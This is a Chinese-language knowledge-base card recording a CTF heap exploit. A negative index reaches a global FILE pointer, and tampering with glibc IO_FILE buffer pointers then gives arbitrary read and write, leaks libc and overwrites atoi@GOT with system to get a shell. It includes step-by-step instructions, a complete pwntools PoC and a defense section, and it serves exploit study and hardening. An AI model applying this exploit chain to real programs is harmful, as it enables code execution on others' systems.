---
id: binary-pwn-heap-iofile-logfile-buffer-ptr-negative-index-arbitrary-rw
title: IO_FILE 缓冲指针攻击：负索引越界改全局 log_file 的 _IO_read_ptr 任意读泄 libc，再借 _IO_buf_base 同步 _IO_write_ptr 把 atoi@GOT 写成 system（glibc 2.35 免 vtable 劫持）
type: scenario
domain: binary
path: binary/pwn/heap
technique: iofile-buffer-ptr-negative-index-arbitrary-rw
tags:
- pwn
- glibc
- io-file
- fsop
- arbitrary-read
- arbitrary-write
- got-overwrite
- negative-index
- glibc-2.35
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1040
  verified_at: '2026-12-10T12:23:37+08:00'
  notes: 已对照原文全文与15张图片核对：bss 中 log_file(0x6020E0) 与 wizards(0x6020F0) 相邻、wizard 负索引检查缺陷、*(v3+40)>49 通过条件、fread+write 回显通道、_IO_read_ptr< _IO_read_end 快速路径任意读、underflow 把写指针族同步到 _IO_buf_base、-50+len 副作用精调 _IO_write_ptr、atoi@GOT 改 system 均与原文及 gdb/glibc 源码截图一致；2.35 仅原文测试环境标注，未填 affected_versions；PoC 未复跑
url: /docs/binary/pwn/heap/binary-pwn-heap-iofile-logfile-buffer-ptr-negative-index-arbitrary-rw/
draft: false
kb_aliases:
- IO_FILE 结构体 attack
- log_file 结构体攻击
- wizards[-2] 越界到 log_file
- _IO_read_ptr 任意读
- _IO_buf_base 同步 _IO_write_ptr
- glibc 2.35 免 vtable FSOP
---

## 一句话结论

菜单题的负索引越界让 `wizards[-2]` 恰好命中紧邻对象数组的全局 `FILE *log_file`，把程序对日志 FILE 的 `fwrite`/`fread`（write_spell/read_spell）改造成任意读写：把 `_IO_read_ptr/_IO_read_end` 指向目标地址后，fread 走「缓冲区未耗尽直接返回」路径、不经系统调用即从目标内存取 0x20 字节由 write(1) 输出（泄 atoi@GOT → libc）；再设 `_IO_buf_base` 使其在 `_IO_file_underflow` 中把 `_IO_write_base/_IO_write_ptr/_IO_write_end` 同步到 buf_base，用 -2 索引每次 `-50+len` 的副作用把 `_IO_write_ptr` 精确退到 atoi@GOT，写入 system，最后输入 sh 经 atoi 触发 system 拿 shell。全程只改缓冲指针与 flags、不伪造 vtable，因此不受 glibc 2.35 vtable 校验限制。

## 原理

- **负索引踩到相邻全局变量**：`.bss` 布局为 `log_file`（0x6020E0，`FILE *`）在前、`wizards[3]`（0x6020F0）在后，两者相邻；`wizards[-2]` 即 `*(0x6020E0)` = log_file 指针。wizard 函数只做 `!wizards[v1] || v1 > 2` 的检查，负数索引不被拦截。取 `v3 = wizards[-2] = log_file` 后，`*(v3+40)` 正是 `struct _IO_FILE` 偏移 0x28 的 `_IO_write_ptr`（>49 即通过检查进入施法路径）。
- **每次施法的指针副作用**：`write_spell` 把输入的 spell 名 fwrite 进 log_file（`_IO_write_ptr` 前进 len），`read_spell` 再从 log_file `fread(0x20)` 并 `write(1, buf, 0x20)` 回显；最后 `*(v3+40) -= 50`：索引 -2 时 v3 是 FILE 结构，即 FILE 的 `_IO_write_ptr -= 50`；索引 0 时 v3 是普通对象，`-=50` 只落在对象 +40 字段上、不动 FILE。因此用 -2 连续施法可让 `_IO_write_ptr` 每次净移动 `len-50` 地回退，同时写入的 NUL 顺带抹平经过的字段，直到写指针落在 FILE 结构体内待改字段之前。
- **任意读**：把 `_flags` 写为原文使用的 0xFBAD24A8，并将 `_IO_read_ptr = 目标地址`、`_IO_read_end = 目标地址+0x100`。glibc `_IO_file_underflow` 开头即判断 `if (fp->_IO_read_ptr < fp->_IO_read_end) return *fp->_IO_read_ptr;`——缓冲区"未耗尽"时直接返回已有字节、不触发 SYSREAD；read_spell 的 `fread(0x20)` 因此从目标地址拷出 0x20 字节，`write(1)` 原样输出 → 泄漏 atoi@GOT，减 atoi 符号偏移得 libc 基址。
- **任意写指针来源**：当 `_IO_read_ptr >= _IO_read_end` 时 fread 进入 underflow 主路径，在 `_IO_switch_to_get_mode(fp)` 之后无条件执行 `read_base = read_ptr = buf_base; read_end = buf_base; write_base = write_ptr = write_end = buf_base`，再做 SYSREAD。把 `_IO_buf_base` 预置为 atoi@GOT+0x80、`_IO_buf_end` 指向更大范围，就能让下一次 fread 把三个写指针一起同步到 GOT 附近——这就是"控制 buf_base 即控制 write_ptr"。
- **精确落点与 GOT 覆写**：写指针族被同步到 buf_base 后，继续用 -2 索引的 `-=50+len` 副作用把 `_IO_write_ptr` 从 buf_base 退到 atoi@GOT（原文用 1+11+11 字节三步），再以索引 0 调 write_spell，fwrite 把 `system` 地址写进 atoi@GOT。之后程序用 atoi 解析菜单输入，`sendline('sh')` 即 `system("sh")`。
- **为什么 glibc 2.35 可用**：技法只改 FILE 的 flags 与缓冲指针，经 `_IO_file_underflow`/`_IO_file_xsputn` 的正常代码路径生效，不伪造 vtable、不劫持 `_IO_FILE_jumps`，所以 vtable 校验不构成阻挡；同时也不依赖 `__free_hook`（2.34+ 已移除）。
- **环境细节**：log FILE 由 fopen 在 brk 堆上（本例结构体 0xef22a0，落在低 32 位），exp 对 `&log_file` 槽的 fread 只取前 4 字节（`u32`）即得结构体地址；常规 ASLR 环境应读满 6–8 字节按真实布局处理。二进制 No PIE，`&log_file=0x6020E0`、`atoi@GOT≈0x602080` 固定。

## 触发条件

- 对象指针数组与全局 `FILE *`（或运行时被 fopen 赋值的 FILE 指针）在 .bss 相邻，索引访问只校验上界或只校验非空，负数索引可达且能读到该 FILE 指针。
- FILE 已初始化（先 create 对象并正常施法一次），FILE+0x28（`_IO_write_ptr`）为正且 >49，才能进入写路径。
- 程序自身既向该 FILE fwrite（写日志/回显）、又从它 fread 并输出（read_spell 的 fread+write(1)），即存在「写进 FILE 缓冲、再从 FILE 读出」的现成通道，篡改缓冲指针才能直接转化为任意读/写。
- 二进制无 PIE（GOT/BSS 地址可预测）或已有地址泄漏；目标 libc 的 atoi/system 偏移已知。
- glibc FILE 布局与 `_IO_file_underflow` 行为符合本例（2.3x 系列；2.35 实测可打）。

## 利用步骤

1. **初始化**：`create('flag')` 后再正常 `wizard(0,'flag')`，确保 log_file 已打开、缓冲指针就绪；确认 `wizards[-2]` 指向 log_file。
2. **回退写指针**：用索引 -2 连续施法（8 次 1 字节 + 1 次 13 字节 + 3 次 1 字节），借 `_IO_write_ptr -= 50` 与写入长度叠加，把写指针每次净移 `len-50` 地退到 FILE 结构内可写区附近（沿途 NUL 顺手抹平字段）。
3. **泄 libc**：以索引 0 写 `_flags=0xFBAD24A8`，再写 `_IO_read_ptr=atoi@GOT`、`_IO_read_end=atoi@GOT+0x100`（索引 0 时 `-=50` 只改对象，不动 FILE）；下一次 read_spell 的 fread+write(1) 输出 GOT 内容，`recv(8)` 得 atoi 地址 → libc 基址。
4. **泄 FILE 地址**：`wizard(-2,p64(0)*3)` 清 24 字节，再以索引 0 设 `_IO_read_ptr=0x6020E0(&log_file)`、`_IO_read_end=0x6020E0+0x50`、`_IO_read_base=0x6020E0`；下一次 fread 从该 BSS 槽读出 log_file 指针，取低 4 字节得 FILE 结构体地址（本例 heap 在低 32 位）。
5. **同步写指针**：写 `_IO_write_base=log_addr+0x80`、`_IO_write_ptr=0xdeadbeef`、`_IO_write_end=log_addr+0x80` 占位，再写 `_IO_buf_base=atoi@GOT+0x80`、`_IO_buf_end=atoi@GOT+0x800`；下一次 fread 触发 underflow，把 write_base/write_ptr/write_end 全部置为 `_IO_buf_base`。
6. **落点覆写**：用索引 -2 的 `-=50+len` 副作用把 `_IO_write_ptr` 从 buf_base 退到 atoi@GOT（原文 1+11+11 字节三步，净 -0x7F），再以索引 0 写入 `p64(system)`。
7. **触发**：`sendline('sh')` → 程序用 atoi 解析输入，atoi@GOT 已是 system → `system("sh")`。

## PoC

```python
create('flag'); wizard(0, 'flag')            # 初始化 log_file

for _ in range(8): wizard(-2, b'\x00')       # 索引 -2：v3=log_file，_IO_write_ptr 每次 -50+len
wizard(-2, b'\x00'*13)
for _ in range(3): wizard(-2, b'\x00')

wizard(0, b'\x00' + p64(0xFBAD24A8))         # 索引 0：-=50 落在对象上，不动 FILE
wizard(0, p64(elf.got['atoi']) + p64(elf.got['atoi'] + 0x100))
atoi_addr = u64(io.recv(8)); libc_base = atoi_addr - libc.sym['atoi']

wizard(-2, p64(0)*3)                         # 清 24 字节
wizard(0, b'\x00'*2 + p64(0xFBAD24A8))
wizard(0, p64(0x6020E0) + p64(0x6020E0+0x50) + p64(0x6020E0))   # 读 log_file 指针槽
log_addr = u32(io.recv(4))                   # 本例 FILE 结构体在低 32 位

wizard(0, p64(log_addr+0x80) + p64(0xdeadbeef) + p64(log_addr+0x80))   # write_base/ptr/end 占位
wizard(0, p64(elf.got['atoi']+0x80) + p64(elf.got['atoi']+0x800))      # _IO_buf_base/_IO_buf_end

wizard(-2, b'\x00')                          # 把 _IO_write_ptr 退到 atoi@GOT
wizard(-2, b'\x00'*11)
wizard(-2, b'\x00'*11)
wizard(0, p64(libc_base + libc.sym['system']))   # atoi@GOT = system

io.sendlineafter('choice>> ', 'sh')
```

`&log_file=0x6020E0`、atoi@GOT、`+0x80` 等均是该题（No PIE）固定值，换题需按实际符号与布局重算；"FILE 结构体在低 32 位 heap"的 `u32` 取址法依赖运行环境地址布局，常规 ASLR 需读满指针宽度。

## 变体与关联

- [[binary-pwn-format-string-sha256-null-truncate-negative-index-stderr-fsop]]：同为负索引越界改 FILE（stderr）→system，但那条链走 `_IO_wfile_seekoff` + 宽 vtable 函数指针劫持；本卡只改缓冲指针、走 underflow/xsputn 正常路径，不碰 vtable，可对照两种 FILE 攻击面。
- [[binary-pwn-heap-fsop-house-of-some-arbitrary-read-write]]：高版本 glibc 伪造 fake FILE 经 `_wide_vtable`→`_IO_SYSREAD` 的任意读写；本卡用真实 FILE 只改缓冲指针，可对照两种"读写原语"的来源。
- [[binary-pwn-heap-stdout-inplace-vtable-xsputn-save-base-system]]、[[binary-pwn-heap-house-of-orange-topchunk-fsop-io-list-all-system]]：经典 stdout FSOP/vtable 路线，依赖 vtable 可写或旧版校验宽松；本卡是 2.35 下不劫持 vtable 的替代路线。
- 变体：若 `_flags & _IO_NO_READS` 导致读路径被短路，可先清该位；无 read 回显通道时，仅 underflow 的写指针同步仍可做 GOT 写，但需要另一条泄漏；`log_file` 不与数组相邻时可寻找其它可达的全局 `FILE *`/对象数组负索引。

## 检测与防御

- 修复：所有按用户索引的数组访问补 `0 <= idx < N` 下界检查，绝不能用"指针非空"代替边界检查；全局 FILE* 等敏感指针与对象数组之间做隔离/填充，避免相邻可达。
- 加固：PIE 让 GOT/BSS 地址不可预测；Full RELRO 使 GOT 只读，直接断掉 atoi@GOT 覆写；glibc 2.35 的 vtable 校验不覆盖本技法，但可配合编译期 `_FORTIFY_SOURCE` 与指针完整性缓解。
- 检测（CTF/样本）：FILE 的 `_flags` 出现 0xFBAD24A8 等异常组合、`_IO_read_ptr/_IO_read_end` 指向 GOT/代码段、`_IO_write_base/_IO_write_ptr/_IO_write_end` 被同步到 GOT 附近、`_IO_read_base` 与 `_IO_read_ptr` 分离等，都是 IO_FILE 缓冲指针被篡改的现场；调试时可直接打印目标 FILE 结构逐字段核对。
- 说明：本卡为 CTF 完整利用链记录；真实程序中出现同类原语时需按实际 FILE 状态、libc 版本与地址布局评估。
